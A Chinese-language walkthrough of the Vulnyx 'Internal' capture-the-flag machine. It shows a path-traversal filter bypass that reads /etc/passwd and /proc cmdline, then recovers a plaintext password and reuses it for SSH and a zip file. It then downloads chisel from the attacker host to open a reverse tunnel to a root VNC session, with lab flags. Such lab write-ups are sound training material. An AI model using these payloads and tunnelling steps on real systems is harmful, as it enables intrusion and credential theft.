---
date: 2024-11-17T21:03:50+08:00
title : 'Vulnyx-Internal'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ curl  http://192.168.31.200/ 2>/dev/null | grep .php
      <h1 class="logo"><a href="internal-item.php?item=index.html#hero">Day</a></h1>
            <form action="forms/contact.php" method="post" role="form" class="php-email-form">
  <script src="assets/vendor/php-email-form/validate.js"></script>

$ curl http://192.168.31.200/internal-item.php?item=../../../etc/passwd
<pre>
</pre>

$ curl http://192.168.31.200/internal-item.php?item=....//....//....//etc/passwd
<pre>
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
admin:x:1000:1000:admin,,,:/home/admin:/bin/bash
</pre>

$ cat make_num_dir.py
with open('num.dir', 'a', encoding='utf-8') as f:
    for i in range (1,5001):
        f.write(str(i) + '\n')
$ python make_num_dir.py
```

获得一个字典

```text
$ wfuzz -c --hh 13,40,226,26,42,159 -w num.dir http://192.168.0.112/internal-item.php?item=....//....//....//proc/FUZZ/cmdline
000000001:   200        2 L      2 W        24 Ch       "1"
000000259:   200        2 L      2 W        118 Ch      "259"
000000258:   200        2 L      2 W        31 Ch       "258"
000000270:   200        2 L      2 W        41 Ch       "270"
000000246:   200        2 L      2 W        44 Ch       "246"
000000183:   200        2 L      2 W        43 Ch       "183"
000000227:   200        2 L      2 W        44 Ch       "227"
000000355:   200        2 L      4 W        59 Ch       "355"
000000327:   200        2 L      2 W        100 Ch      "327"
000000377:   200        2 L      9 W        69 Ch       "377"
000000446:   200        2 L      2 W        76 Ch       "446"
000000473:   200        2 L      2 W        28 Ch       "473"
000000497:   200        2 L      2 W        16 Ch       "497"
```

这个地方要一点一点去去掉那些数据相同的东西，然后你可以去用写一个bash脚本来自动化获取，但是你手动筛选完剩下的数据不多，所以我这里就直接手动去curl看一下数据了

```text
$ curl 'http://192.168.0.112/internal-item.php?item=....//....//....//proc/327/cmdline' --output a
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100   100  100   100    0     0  51177      0 --:--:-- --:--:-- --:--:--   97k

$ cat a
<pre>
python3/home/admin/python3HTTPSAuthServer.py--port9999--authadmin:4dM1Nt3rN4LP4zZ</pre>
```

这里获得一组凭据，admin:4dM1Nt3rN4LP4zZ

尝试ssh连接

```text
$ ssh admin@192.168.0.112
admin@192.168.0.112's password:
Linux internal 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64
Last login: Mon May  8 17:18:54 2023 from 192.168.1.10
admin@internal:~$ id
uid=1000(admin) gid=1000(admin) grupos=1000(admin)

admin@internal:~$ cat user.txt
22c15f8a6b80b178f36f3fcf5053bd82

admin@internal:~$ cd ...
admin@internal:~/...$ ls -la
-rw-r--r-- 1 admin admin  198 may  8  2023 internalkey.zip

admin@internal:~/...$ unzip internalkey.zip
Archive:  internalkey.zip
[internalkey.zip] passwd password:
   skipping: passwd                  incorrect password
```

我们拿到本地来进行破解

```text
admin@internal:~/...$ which python python3
/usr/bin/python3
admin@internal:~/...$ python3 -m http.server 7777
Serving HTTP on 0.0.0.0 port 7777 (http://0.0.0.0:7777/) ...
192.168.0.179 - - [18/Nov/2024 12:24:54] "GET /internalkey.zip HTTP/1.1" 200 -

$ john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:00 DONE (2024-11-18 06:25) 0g/s 23513Kp/s 23513Kc/s 23513KC/s "2parrow"..*7¡Vamos!
Session completed.
```

看到破解失败，我们尝试与ssh密码相同的密码

```text
admin@internal:~/...$ unzip internalkey.zip
Archive:  internalkey.zip
[internalkey.zip] passwd password:
 extracting: passwd
```

可以看到成功解压

```text
admin@internal:~/...$ ss -ltnp
State      Recv-Q     Send-Q         Local Address:Port           Peer Address:Port     Process
LISTEN     0          128                  0.0.0.0:22                  0.0.0.0:*
LISTEN     0          5                  127.0.0.1:5901                0.0.0.0:*
LISTEN     0          5                    0.0.0.0:9999                0.0.0.0:*         users:(("python3",pid=327,fd=3))
LISTEN     0          128                     [::]:22                     [::]:*
LISTEN     0          5                      [::1]:5901                   [::]:*
LISTEN     0          511                        *:80                        *:*

admin@internal:~/...$ nc 127.0.0.1 5901
RFB 003.008
```

通过我们搜索可以知道这是一个VNC实例的信息

我们利用 chisel 程序把本地的vnc程序推给我们的程序机

```text
$ chisel server --port 4321 --reverse
2024/11/20 03:40:15 server: Reverse tunnelling enabled
2024/11/20 03:40:15 server: Fingerprint OfuRcwnmEk9Rg4snSgnUxfxZoZdsfbH4djZtcghuBfQ=
2024/11/20 03:40:15 server: Listening on http://0.0.0.0:4321

admin@internal:~$ wget http://192.168.31.230/chisel

admin@internal:~$ ./chisel client 192.168.31.230:4321 R:5901:127.0.0.1:5901
2024/11/20 09:40:47 client: Connecting to ws://192.168.31.230:4321
2024/11/20 09:40:47 client: Connected (Latency 427.214µs)

$ chisel server --port 4321 --reverse
2024/11/20 03:40:47 server: session#1: Client version (1.10.1) differs from server version (1.10.1-0kali1)
2024/11/20 03:40:47 server: session#1: tun: proxy#R:5901=>5901: Listening

$ vncviewer 127.0.0.1::5901 -passwd passwd
Connected to RFB server, using protocol version 3.8
Performing standard VNC authentication
Authentication successful
Desktop name "internal:1 (root)"
VNC server default format:
  32 bits per pixel.
  Least significant byte first in each pixel.
  True colour: max red 255 green 255 blue 255, shift red 16 green 8 blue 0
Using default colormap which is TrueColor.  Pixel format:
  32 bits per pixel.
  Least significant byte first in each pixel.
  True colour: max red 255 green 255 blue 255, shift red 16 green 8 blue 0
Same machine: preferring raw encoding


root@internal:~# cat root.txt
94f50378a53c0c1eb0899494e352766b
```
